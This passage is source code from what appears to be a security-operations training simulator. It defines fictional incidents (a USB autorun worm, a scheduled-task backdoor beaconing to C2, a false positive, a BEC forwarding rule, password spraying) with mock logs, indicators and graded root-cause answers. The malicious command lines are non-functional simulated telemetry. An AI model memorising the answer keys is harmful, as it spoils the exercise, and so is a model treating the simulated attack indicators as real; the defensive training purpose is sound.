          `Unknown USB mass storage (VID_0781&PID_5567 "Promo_Vendor_2026") mounted on ${ep.hostname}, launching hidden usb_loader.vbs. Quarantine file, kill process & block/eject USB device in EDR!`,
          `未承認USB (VID_0781&PID_5567) が ${ep.hostname} に接続され usb_loader.vbs が起動。隔離・プロセス終了・USB遮断を実施！`,
          `未知 U 盘 (VID_0781&PID_5567) 插入 ${ep.hostname} 并自动运行隐藏脚本 usb_loader.vbs。请隔离文件、终止进程并在 EDR 中禁用该 USB 设备！`,
        ),
        severity: 'High',
        urgency: 'High',
        difficulty: 'L1',
        ep,
        username: user.username,
        sourceIp: ep.ip,
        scopeAssets: [ep.hostname, user.username, 'USBSTOR VID_0781&PID_5567'],
        iocs: ['VID_0781&PID_5567', 'E:\\usb_loader.vbs', 'EVT-6416', 'EVT-20001'],
        requiresQuarantine: true,
        requiresProcessKill: true,
        requiresPersistenceRemoval: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_usb_ok',
            label: L(
              `Perangkat USB tidak resmi (VID_0781&PID_5567) mengeksekusi payload berbahaya usb_loader.vbs di ${ep.hostname}.`,
              `Unauthorized USB drive (VID_0781&PID_5567) executed malicious payload usb_loader.vbs on ${ep.hostname}.`,
              `未承認USBデバイス (VID_0781&PID_5567) が ${ep.hostname} で悪意ある usb_loader.vbs を実行した。`,
              `未授权 USB 设备 (VID_0781&PID_5567) 在 ${ep.hostname} 上运行了恶意载荷 usb_loader.vbs。`,
            ),
            correct: true,
          },
          {
            id: 'rc_usb_w1',
            label: L(
              'Koneksi keyboard & mouse USB standar kantor.',
              'Standard corporate USB keyboard and mouse HID connection.',
              '社給USBキーボード・マウスの通常接続。',
              '公司配发的标准 USB 键鼠接入。',
            ),
            correct: false,
          },
          {
            id: 'rc_usb_w2',
            label: L(
              'Pembaruan driver kartu grafis otomatis dari NusaOS.',
              'Automatic NusaOS display driver update.',
              'NusaOSによるグラフィックドライバの自動更新。',
              'NusaOS 自动更新显卡驱动程序。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[DeviceControl/SIEM] Unauthorized USB storage (VID_0781&PID_5567) & script launch on ${ep.hostname}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus2,
          eventId: 'EVT-6416',
          category: 'policy',
          severity: 'High',
          sourceIp: ep.ip,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Perangkat USB mass-storage tak terdaftar (VID_0781&PID_5567) terdeteksi pada ${ep.hostname}.`,
            `Unregistered USB mass-storage device (VID_0781&PID_5567) mounted on ${ep.hostname}.`,
            `${ep.hostname} に未登録USBストレージ (VID_0781&PID_5567) が接続されました。`,
            `${ep.hostname} 挂载了未登记的 USB 存储设备 (VID_0781&PID_5567)。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-1116',
          category: 'malware',
          severity: 'High',
          sourceIp: ep.ip,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            'NusaShield mendeteksi skrip Worm.USBAutoRun.VBS dijalankan dari drive E:\\.',
            'NusaShield detected Worm.USBAutoRun.VBS launched from removable drive E:\\.',
            'リムーバブルドライブ E:\\ から Worm.USBAutoRun.VBS の実行を検知。',
            'NusaShield 检测到移动盘 E:\\ 启动了蠕虫脚本 Worm.USBAutoRun.VBS。',
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'System',
          level: 'Warning',
          eventId: '20001',
          source: 'USBSTOR-DeviceControl',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          processName: 'cscript.exe',
          pid,
          sha256: sha,
          summary: L(
            'USBSTOR Volume "Promo_Vendor_2026" (E:\\) memicu cscript.exe E:\\usb_loader.vbs.',
            'USBSTOR Volume "Promo_Vendor_2026" (E:\\) spawned cscript.exe E:\\usb_loader.vbs.',
            'USBボリューム E:\\ から cscript.exe E:\\usb_loader.vbs が起動されました。',
            'USB 卷 "Promo_Vendor_2026" (E:\\) 触发了 cscript.exe E:\\usb_loader.vbs。',
          ),
          detail: L(
            `Hardware ID: USB\\VID_0781&PID_5567 | PID: ${pid} | SHA-256: ${sha} | Policy: Removable Storage Blocked.`,
            `Hardware ID: USB\\VID_0781&PID_5567 | PID: ${pid} | SHA-256: ${sha} | Policy: Removable Storage Blocked.`,
            `ハードウェアID: USB\\VID_0781&PID_5567 | PID: ${pid} | リムーバブルメディア禁止ポリシー違反。`,
            `硬件 ID: USB\\VID_0781&PID_5567 | PID: ${pid} | 违反公司移动存储管控策略。`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      malware: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        threatName: 'Worm.USBAutoRun.VBS',
        filePath: 'E:\\usb_loader.vbs',
        sha256: sha,
        severity: 'High',
        detectedAt: officeTime,
        status: 'Active',
        incidentId: code,
      },
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'cscript.exe',
        user: user.username,
        cpuPct: 21,
        memMb: 74,
        commandLine: 'cscript.exe //NoLogo E:\\usb_loader.vbs --copy-hidden',
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
      persistence: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        kind: 'usb_device',
        name: 'USBSTOR "Promo_Vendor_2026"',
        location: 'USB\\VID_0781&PID_5567 (Drive E:\\)',
        detail: L(
          'Flashdisk eksternal tidak terdaftar yang masih terpasang di port USB workstation.',
          'Unauthorized external USB flash drive still mounted on workstation USB port.',
          'ワークステーションのUSBポートに装着されたままの未承認USBメモリ。',
          '仍插在工作站 USB 接口上的未授权外部 U 盘。',
        ),
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 17. PERSISTENCE & MALWARE SURVIVING REBOOT
  // ---------------------------------------------------------------------------
  if (preset === 'malware_persistence') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `Malware Persistence (Scheduled Task) Muncul Kembali di ${ep.hostname}`,
          `Persistent Malware (Scheduled Task) Re-emerging After Reboot on ${ep.hostname}`,
          `${ep.hostname} で再起動後に復活する永続化マルウェア検知`,
          `${ep.hostname} 检测到重启后复发的持久化恶意软件`,
        ),
        summary: L(
          `Backdoor agent_helper.exe muncul kembali setelah reboot karena Scheduled Task tersembunyi "\\Microsoft\\NusaUpdateHelper" (EVT-4698). Hapus persistensi, karantina, hentikan proses, blokir C2, & jalankan Deep Scan untuk memastikan ancaman tidak muncul lagi!`,
          `Backdoor agent_helper.exe re-spawned after reboot via hidden Scheduled Task "\\Microsoft\\NusaUpdateHelper" (EVT-4698). Remove persistence, quarantine, kill process, block C2 & run Deep Scan to verify threat does not return!`,
          `隠しタスク「NusaUpdateHelper」により再起動後にバックドアが復活！永続化削除・隔離・プロセス終了・C2遮断後にディープスキャンで再発防止を検証してください！`,
          `由于隐藏计划任务 "\\Microsoft\\NusaUpdateHelper" (EVT-4698)，后门 agent_helper.exe 在重启后再次复活！请清除持久化项、隔离查杀、终止进程、封禁 C2 并运行深度扫描验证彻底清除！`,
        ),
        severity: 'Critical',
        urgency: 'High',
        difficulty: 'L3',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, '\\Microsoft\\NusaUpdateHelper', 'agent_helper.exe'],
        iocs: ['\\Microsoft\\NusaUpdateHelper', 'agent_helper.exe', extIp, 'EVT-4698'],
        requiresQuarantine: true,
        requiresProcessKill: true,
        requiresIpBlock: true,
        requiresPersistenceRemoval: true,
        requiresIsolate: true,
        requiresDeepScan: true,
        rootCauseOptions: [
          {
            id: 'rc_pers_ok',
            label: L(
              `Malware bertahan setelah reboot melalui Scheduled Task tersembunyi "\\Microsoft\\NusaUpdateHelper" yang menjalankan ulang agent_helper.exe.`,
              `Malware survived reboot via hidden Scheduled Task "\\Microsoft\\NusaUpdateHelper" re-launching agent_helper.exe.`,
              `隠しスケジュールタスク「NusaUpdateHelper」により再起動後も agent_helper.exe が自動再実行された。`,
              `恶意软件通过隐藏计划任务 "\\Microsoft\\NusaUpdateHelper" 实现重启持久化并重新拉起 agent_helper.exe。`,
            ),
            correct: true,
          },
          {
            id: 'rc_pers_w1',
            label: L(
              'Kegagalan baterai CMOS BIOS menyebabkan jam sistem kembali ke tahun 2020.',
              'Dead BIOS CMOS battery resetting the system clock.',
              'BIOS CMOS電池切れによるシステム時刻リセット。',
              '主板 CMOS 电池没电导致系统时间重置。',
            ),
            correct: false,
          },
          {
            id: 'rc_pers_w2',
            label: L(
              'False positive dari jadwal pemindaian antivirus malam hari.',
              'False positive from nightly antivirus scheduled scan.',
              '夜間の定期ウイルススキャンによる誤検知。',
              '夜间定时杀毒扫描任务引发的误报。',
            ),
            correct: false,
          },
        ],
        timelineFirst: `[EDR/SIEM] Persistence task "\\Microsoft\\NusaUpdateHelper" re-spawned backdoor on ${ep.hostname}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus4,
          eventId: 'EVT-4698',
          category: 'policy',
          severity: 'Critical',
          sourceIp: ep.ip,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            'Scheduled Task baru "\\Microsoft\\NusaUpdateHelper" dibuat dengan trigger OnBoot/Every 10m.',
            'New Scheduled Task "\\Microsoft\\NusaUpdateHelper" created with OnBoot / Every 10m trigger.',
            '起動時および10分毎に実行される不審タスク「NusaUpdateHelper」が作成されました。',
            '创建了开机及每 10 分钟触发的异常计划任务 "\\Microsoft\\NusaUpdateHelper"。',
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-5156',
          category: 'network',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Backdoor agent_helper.exe kembali menghubungi C2 ${extIp}:443 setelah workstation menyala.`,
            `Backdoor agent_helper.exe resumed C2 callback to ${extIp}:443 after reboot.`,
            `再起動後にバックドア agent_helper.exe が ${extIp}:443 への通信を再開。`,
            `主机重启后后门程序 agent_helper.exe 再次向 C2 ${extIp}:443 发起回连。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '4698',
          source: 'Microsoft-Windows-Security-Auditing',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          processName: 'agent_helper.exe',
          pid,
          sha256: sha,
          summary: L(
            'Task Scheduler mengeksekusi ulang binary unsigned C:\\ProgramData\\NusaCache\\agent_helper.exe.',
            'Task Scheduler re-launched unsigned binary C:\\ProgramData\\NusaCache\\agent_helper.exe.',
            'タスクスケジューラが未署名バイナリ agent_helper.exe を再起動しました。',
            '计划任务重新拉起了未签名程序 C:\\ProgramData\\NusaCache\\agent_helper.exe。',
          ),
          detail: L(
            `Task: \\Microsoft\\NusaUpdateHelper | PID: ${pid} | SHA-256: ${sha} | Warning: Removing file without deleting task will cause re-infection on Deep Scan!`,
            `Task: \\Microsoft\\NusaUpdateHelper | PID: ${pid} | SHA-256: ${sha} | Warning: Removing file without deleting task will cause re-infection on Deep Scan!`,
            `タスク: \\Microsoft\\NusaUpdateHelper | 警告: タスクを削除しないとスキャン時に再発します！`,
            `任务: \\Microsoft\\NusaUpdateHelper | 警告：若不先删除持久化计划任务，深度扫描/重启后恶意软件将再次复发！`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      malware: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        threatName: 'Backdoor.NusaPersist.B',
        filePath: 'C:\\ProgramData\\NusaCache\\agent_helper.exe',
        sha256: sha,
        severity: 'Critical',
        detectedAt: officeTime,
        status: 'Active',
        incidentId: code,
      },
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'agent_helper.exe',
        user: 'SYSTEM',
        cpuPct: 22,
        memMb: 96,
        commandLine: `C:\\ProgramData\\NusaCache\\agent_helper.exe --beacon ${extIp}`,
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'agent_helper.exe',
        localPort: 55108,
        remoteIp: extIp,
        remotePort: 443,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: 520,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
      persistence: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        kind: 'scheduled_task',
        name: '\\Microsoft\\NusaUpdateHelper',
        location: 'Task Scheduler -> \\Microsoft\\NusaUpdateHelper (OnBoot)',
        detail: L(
          'Tugas terjadwal tersembunyi yang memulihkan agent_helper.exe setiap 10 menit / saat reboot.',
          'Hidden scheduled task restoring agent_helper.exe every 10 minutes / on boot.',
          '10分毎および起動時に agent_helper.exe を復元する隠しタスク。',
          '每 10 分钟及开机时自动恢复 agent_helper.exe 的隐藏计划任务。',
        ),
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 18. FALSE POSITIVE FROM SECURITY SYSTEM
  // ---------------------------------------------------------------------------
  if (preset === 'false_positive') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    const fpVariant = pick([
      {
        proc: 'NusaBackupAgent.exe',
        cmd: 'C:\\Program Files\\NusaBackup\\NusaBackupAgent.exe --incremental --dest 10.10.0.20',
        destIp: '10.10.0.20',
        destDomain: 'nas01.nusantara.local',
        descId: `Aturan heuristik SIEM memicu peringatan transfer data besar dari ${ep.hostname}. Periksa Event Viewer & EDR sebelum mengambil tindakan containment!`,
        descEn: `A SIEM heuristic rule triggered a high-volume transfer alert on ${ep.hostname}. Verify Event Viewer & EDR signature/destination before taking containment action!`,
        descJa: `SIEMヒューリスティックが ${ep.hostname} の大量転送を警告。封じ込め前にイベントログとEDRの署名・宛先を必ず検証してください！`,
        descZh: `SIEM 启发式规则触发了 ${ep.hostname} 的大流量传输告警。在执行隔离/封禁前，请务必在事件查看器与 EDR 中核验进程签名与目标地址！`,
        reasonId: `False Positive: Proses NusaBackupAgent.exe bertanda tangan resmi PT Nusantara Digital dan hanya mengirim backup terjadwal ke NAS internal (10.10.0.20).`,
        reasonEn: `False Positive: NusaBackupAgent.exe is officially signed by PT Nusantara Digital performing scheduled backup to internal NAS (10.10.0.20).`,
        reasonJa: `誤検知 (False Positive): NusaBackupAgent.exe は正規署名済みで社内NAS (10.10.0.20) への定期バックアップです。`,
        reasonZh: `安全误报 (False Positive)：NusaBackupAgent.exe 具有公司官方数字签名，仅向内网 NAS (10.10.0.20) 执行定时备份。`,
      },
      {
        proc: 'NusantaraERP_Updater.exe',
        cmd: 'C:\\Program Files\\NusantaraERP\\NusantaraERP_Updater.exe --verify-sig --server 10.10.0.15',
        destIp: '10.10.0.15',
        destDomain: 'erp.nusantara.local',
        descId: `SIEM menandai perubahan biner & koneksi port 443 dari ${ep.hostname}. Periksa tanda tangan digital proses dan alamat IP tujuan sebelum isolasi!`,
        descEn: `SIEM flagged binary modification & port 443 traffic on ${ep.hostname}. Inspect process digital signature and destination IP before isolating!`,
        descJa: `SIEMが ${ep.hostname} のバイナリ変更と443通信を検知。隔離前にデジタル署名と宛先IPを確認してください！`,
        descZh: `SIEM 告警 ${ep.hostname} 出现程序更新与 443 连接。请在隔离前先核查数字签名与目标服务器 IP！`,
        reasonId: `False Positive: Pembaruan resmi NusantaraERP_Updater.exe (Signed) terhubung ke server ERP internal (10.10.0.15) sesuai jendela maintenance IT.`,
        reasonEn: `False Positive: Legitimate signed NusantaraERP_Updater.exe connecting to internal ERP server (10.10.0.15) during IT maintenance window.`,
        reasonJa: `誤検知 (False Positive): 正規署名済み NusantaraERP_Updater.exe による社内ERP (10.10.0.15) からの公式アップデート。`,
        reasonZh: `安全误报 (False Positive)：官方签名程序 NusantaraERP_Updater.exe 在维护窗口内从内部 ERP (10.10.0.15) 拉取更新。`,
      },
    ]);
    return {
      incident: baseCase({
        title: L(
          `Peringatan Heuristik: Aktivitas Anomali Terdeteksi di ${ep.hostname}`,
          `Heuristic Alert: Anomalous Activity Flagged on ${ep.hostname}`,
          `ヒューリスティック警告: ${ep.hostname} で異常活動の疑い`,
          `启发式告警：${ep.hostname} 检测到疑似异常活动`,
        ),
        summary: L(fpVariant.descId, fpVariant.descEn, fpVariant.descJa, fpVariant.descZh),
        severity: 'Medium',
        urgency: 'Medium',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: fpVariant.destIp,
        scopeAssets: [ep.hostname, user.username, fpVariant.destDomain],
        iocs: [fpVariant.proc, fpVariant.destIp, fpVariant.destDomain, 'EVT-5156'],
        isFalsePositive: true,
        requiresIsolate: false,
        minEvidenceCount: 1,
        rootCauseOptions: [
          {
            id: 'rc_fp_ok',
            label: L(fpVariant.reasonId, fpVariant.reasonEn, fpVariant.reasonJa, fpVariant.reasonZh),
            correct: true,
          },
          {
            id: 'rc_fp_w1',
            label: L(
              `Eksfiltrasi ransomware berbahaya ke server C2 luar negeri (${fpVariant.destIp}).`,
              `Malicious ransomware exfiltration to a foreign C2 server (${fpVariant.destIp}).`,
              `海外C2サーバー (${fpVariant.destIp}) へのランサムウェアデータ持ち出し。`,
              `勒索软件向境外 C2 服务器 (${fpVariant.destIp}) 外泄数据。`,
            ),
            correct: false,
          },
          {
            id: 'rc_fp_w2',
            label: L(
              `Serangan brute-force RDP yang membobol akun ${user.username}.`,
              `External RDP brute-force that compromised ${user.username}.`,
              `${user.username} への外部RDP総当たり攻撃。`,
              `外部 RDP 暴力破解攻破了 ${user.username}。`,
            ),
            correct: false,
          },
        ],
        timelineFirst: `[SIEM Heuristic] Potential anomaly raised on ${ep.hostname} — verify if real threat or false positive.`,
      }),
      siemEntries: [
        {
          timestamp: officeTime,
          eventId: 'EVT-5156',
          category: 'network',
          severity: 'Medium',
          sourceIp: fpVariant.destIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Aturan Heuristik #H-204: Transfer 14.2 MB dari ${fpVariant.proc} ke ${fpVariant.destIp} (${fpVariant.destDomain}).`,
            `Heuristic Rule #H-204: 14.2 MB transfer from ${fpVariant.proc} to ${fpVariant.destIp} (${fpVariant.destDomain}).`,
            `ヒューリスティック検知: ${fpVariant.proc} から ${fpVariant.destIp} (${fpVariant.destDomain}) へ14.2MB転送。`,
            `启发式规则 #H-204：${fpVariant.proc} 向 ${fpVariant.destIp} (${fpVariant.destDomain}) 传输 14.2 MB 数据。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Application',
          level: 'Info',
          eventId: '1002',
          source: 'NusaOS-Maintenance',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: fpVariant.destIp,
          processName: fpVariant.proc,
          pid,
          summary: L(
            `Verifikasi Sertifikat OK: ${fpVariant.proc} bertanda tangan resmi PT Nusantara Digital (Server Internal ${fpVariant.destIp}).`,
            `Certificate Verified OK: ${fpVariant.proc} is validly signed by PT Nusantara Digital (Internal Server ${fpVariant.destIp}).`,
            `署名検証OK: ${fpVariant.proc} は社内公式署名済み（宛先: 社内サーバー ${fpVariant.destIp}）。`,
            `签名验证通过：${fpVariant.proc} 为公司官方签名程序，目标为内部服务器 ${fpVariant.destIp}。`,
          ),
          detail: L(
            `PID: ${pid} | Digital Signature: VALID (CN=PT Nusantara Digital Corp) | Destination: ${fpVariant.destIp} (Internal VLAN 10) | Authorized Change Ticket: CHG-2026-1230. JANGAN isolasi host atau blokir server internal!`,
            `PID: ${pid} | Digital Signature: VALID (CN=PT Nusantara Digital Corp) | Destination: ${fpVariant.destIp} (Internal VLAN 10) | Authorized Change Ticket: CHG-2026-1230. Do NOT isolate host or block internal server!`,
            `PID: ${pid} | 署名: 有効 (PT Nusantara Digital) | 承認済み変更チケット: CHG-2026-1230。隔離・遮断は不要（誤検知としてクローズ）。`,
            `PID: ${pid} | 数字签名: 有效 (PT Nusantara Digital) | 变更单: CHG-2026-1230。切勿隔离主机或封禁内网服务器，请按误报关闭！`,
          ),
          suspicious: false,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: fpVariant.proc,
        user: 'SYSTEM',
        cpuPct: 9,
        memMb: 118,
        commandLine: fpVariant.cmd,
        signed: true,
        suspicious: false,
        status: 'Running',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: fpVariant.proc,
        localPort: 52340,
        remoteIp: fpVariant.destIp,
        remotePort: 443,
        domain: fpVariant.destDomain,
        protocol: 'HTTPS',
        bytesOutKb: 14540,
        suspicious: false,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 20. BUSINESS EMAIL COMPROMISE (BEC) & HIDDEN INBOX FORWARDING
  // ---------------------------------------------------------------------------
  if (preset === 'bec_wire_fraud') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['finance_pc_01', 'finance_pc_02', 'finance_pc_03']);
    return {
      incident: baseCase({
        title: L(
          `Business Email Compromise (BEC): Rule Auto-Forward & Permintaan Transfer di ${ep.hostname}`,
          `Business Email Compromise (BEC): Hidden Forward Rule & Wire Request on ${ep.hostname}`,
          `${ep.hostname} ビジネスメール詐欺(BEC)・不正転送ルール検知`,
          `${ep.hostname} 商业邮件欺诈 (BEC) 与隐藏自动转发规则`,
        ),
        summary: L(
          `Email Gateway melaporkan anomali aturan mailbox pada akun ${user.username} dan email spoofing mengatasnamakan Direksi dari ${extDomain}. Periksa log SIEM/Event Viewer untuk memastikan cakupan kompromi sebelum bertindak.`,
          `Mail Gateway flagged an anomalous inbox rule on ${user.username} alongside a spoofed executive wire email referencing ${extDomain}. Correlate SIEM/Event Viewer logs to verify scope before acting.`,
          `メールゲートウェイが ${user.username} の不審な自動転送ルールと ${extDomain} からの役員なりすましメールを検知。`,
          `邮件网关检测到 ${user.username} 邮箱存在异常转发规则，同时出现关联 ${extDomain} 的高管仿冒转账邮件。请先关联日志核查。`,
        ),
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, user.username, 'Exchange Mail Gateway', 'Finance Wire Workflow'],
        iocs: [extIp, extDomain, 'InboxRule:Forward-Audit', 'EVT-4769', 'EVT-4100'],
        recommendEscalate: true,
        requiresIpBlock: true,
        requiresAccountLock: true,
        requiresPersistenceRemoval: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_bec_ok',
            label: L(
              `Akun email ${user.username} dibajak dari ${extIp} dan dipasang rule auto-forward tersembunyi ke ${extDomain} untuk manipulasi transfer BEC.`,
              `Email account ${user.username} was accessed from ${extIp} and fitted with a hidden forwarding rule to ${extDomain} for BEC wire fraud.`,
              `${extIp} から ${user.username} のメールが乗っ取られ、${extDomain} への隠し転送ルールが設定された。`,
              `${user.username} 邮箱遭 ${extIp} 劫持并植入指向 ${extDomain} 的隐藏自动转发规则，意图实施 BEC 转账欺诈。`,
            ),
            correct: true,
          },
          {
            id: 'rc_bec_w1',
            label: L('Kuota mailbox Exchange penuh sehingga pesan gagal terkirim.', 'Exchange mailbox quota full causing message delivery failure.', 'Exchange容量超過による送信エラー。', 'Exchange 邮箱配额满导致退信。'),
            correct: false,
          },
          {
            id: 'rc_bec_w2',
            label: L('False positive dari aturan Out-of-Office resmi karyawan.', 'False positive from an authorized employee Out-of-Office reply.', '正規の不在通知ルールによる誤検知。', '员工合法自动回复引发的误报。'),
            correct: false,
          },
        ],
        timelineFirst: `[Mail-GW] Anomalous mailbox rule & spoofed executive thread flagged on ${user.username}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus4,
          eventId: 'EVT-4624',
          category: 'auth',
          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Sesi IMAP/OAuth Exchange untuk ${user.username} dibuka dari IP asing ${extIp} (${extGeo}).`,
            `Exchange IMAP/OAuth session for ${user.username} opened from foreign IP ${extIp} (${extGeo}).`,
            `外部IP ${extIp} から ${user.username} のExchange OAuthセッション開始。`,
            `外部 IP ${extIp} (${extGeo}) 建立了 ${user.username} 的 Exchange OAuth 会话。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-4100',
          category: 'policy',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Aturan tersembunyi "Auto-Forward Invoice" dibuat pada mailbox ${user.username} menuju @${extDomain}.`,
            `Hidden rule "Auto-Forward Invoice" created on ${user.username} forwarding finance mail to @${extDomain}.`,
            `${user.username} に外部ドメイン @${extDomain} への隠し自動転送ルールが作成されました。`,
            `${user.username} 邮箱被创建隐藏规则，将财务邮件自动转发至 @${extDomain}。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '4100',
          source: 'Exchange-Audit',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          summary: L(
            `New-InboxRule "Forward-Audit" meneruskan semua email "Invoice/Transfer" ke eksternal (${extDomain}).`,
            `New-InboxRule "Forward-Audit" forwards all "Invoice/Wire" messages to external domain (${extDomain}).`,
            `New-InboxRule により請求書・送金メールが外部 (${extDomain}) へ自動転送設定。`,
            `New-InboxRule 将所有含“Invoice/Transfer”关键词的邮件静默转发至外部域名 (${extDomain})。`,
          ),
          detail: L(
            `SPF: FAIL | Action: MoveToRSS & Forward | Target: finance-relay@${extDomain} | ClientIP: ${extIp}`,
            `SPF: FAIL | Action: MoveToRSS & Forward | Target: finance-relay@${extDomain} | ClientIP: ${extIp}`,
            `SPF: FAIL | 宛先: finance-relay@${extDomain} | 送信元IP: ${extIp}`,
            `SPF: FAIL | 转发目标: finance-relay@${extDomain} | 来源 IP: ${extIp}`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'ExchangeSyncRelay',
        localPort: 54102,
        remoteIp: extIp,
        remotePort: 443,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: 280,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
      persistence: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        kind: 'inbox_rule',
        name: 'InboxRule: Forward-Audit',
        location: `Exchange Mailbox (${user.username}) -> ${extDomain}`,
        detail: L(
          `Aturan auto-forward tersembunyi menyalin seluruh korespondensi pembayaran Finance ke ${extDomain}.`,
          `Hidden inbox rule silently copies Finance payment threads to ${extDomain}.`,
          `経理部の送金メールを ${extDomain} へ自動転送する隠しルール。`,
          `隐藏的邮箱自动转发规则，将财务付款邮件静默转发至 ${extDomain}。`,
        ),
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 21. PASSWORD SPRAYING ACROSS MULTIPLE CORPORATE ACCOUNTS
  // ---------------------------------------------------------------------------
  if (preset === 'password_spraying') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds);
    return {
      incident: baseCase({
        title: L(
          `Password Spraying Lintas 6 Akun AD dari ${extIp} (Target: ${user.username})`,
          `Multi-Account Password Spraying from ${extIp} (Hit: ${user.username})`,
          `${extIp} からの複数アカウントに対するパスワードスプレー攻撃`,
          `来自 ${extIp} 的跨账号密码喷洒攻击（命中：${user.username}）`,
        ),
        summary: L(
          `NusaSSO mencatat 1–2 kegagalan login lambat pada 6 akun karyawan berbeda dari ${extIp} untuk menghindari lockout, lalu 1 login berhasil pada ${user.username}.`,
          `NusaSSO observed slow single-attempt failures across 6 distinct accounts from ${extIp} to evade lockout thresholds, followed by a successful sign-in on ${user.username}.`,
          `${extIp} から6名のアカウントへロックアウト回避型の低速ログイン試行後、${user.username} で成功を検知。`,
          `NusaSSO 监测到 ${extIp} 对 6 个不同员工账号进行低频密码喷洒以规避锁定策略，随后成功登录 ${user.username}。`,
        ),
        severity: 'High',
        urgency: 'High',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [ep.hostname, user.username, 'DC-01 ADFS / NusaSSO', '6 Targeted Accounts'],
        iocs: [extIp, 'EVT-4625 (6 accounts)', 'EVT-4624', 'UserAgent: python-requests/2.31'],
        requiresIpBlock: true,
        requiresAccountLock: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_spray_ok',
            label: L(
              `Serangan password spraying otomatis dari ${extIp} menguji password umum lintas akun dan membobol ${user.username}.`,
              `Automated password spraying from ${extIp} tested common passwords across accounts and compromised ${user.username}.`,
              `${extIp} からの自動パスワードスプレー攻撃で共通パスワードが試され ${user.username} が侵害された。`,
              `${extIp} 发起自动化密码喷洒测试常用弱口令并攻破了 ${user.username}。`,
            ),
            correct: true,
          },
          {
            id: 'rc_spray_w1',
            label: L('Sinkronisasi NTP Domain Controller meleset sehingga Kerberos menolak tiket.', 'Domain Controller NTP drift rejected Kerberos tickets.', 'NTP時刻ずれによるKerberosエラー。', '域控 NTP 时钟偏移导致认证失败。'),
            correct: false,
          },
          {
            id: 'rc_spray_w2',
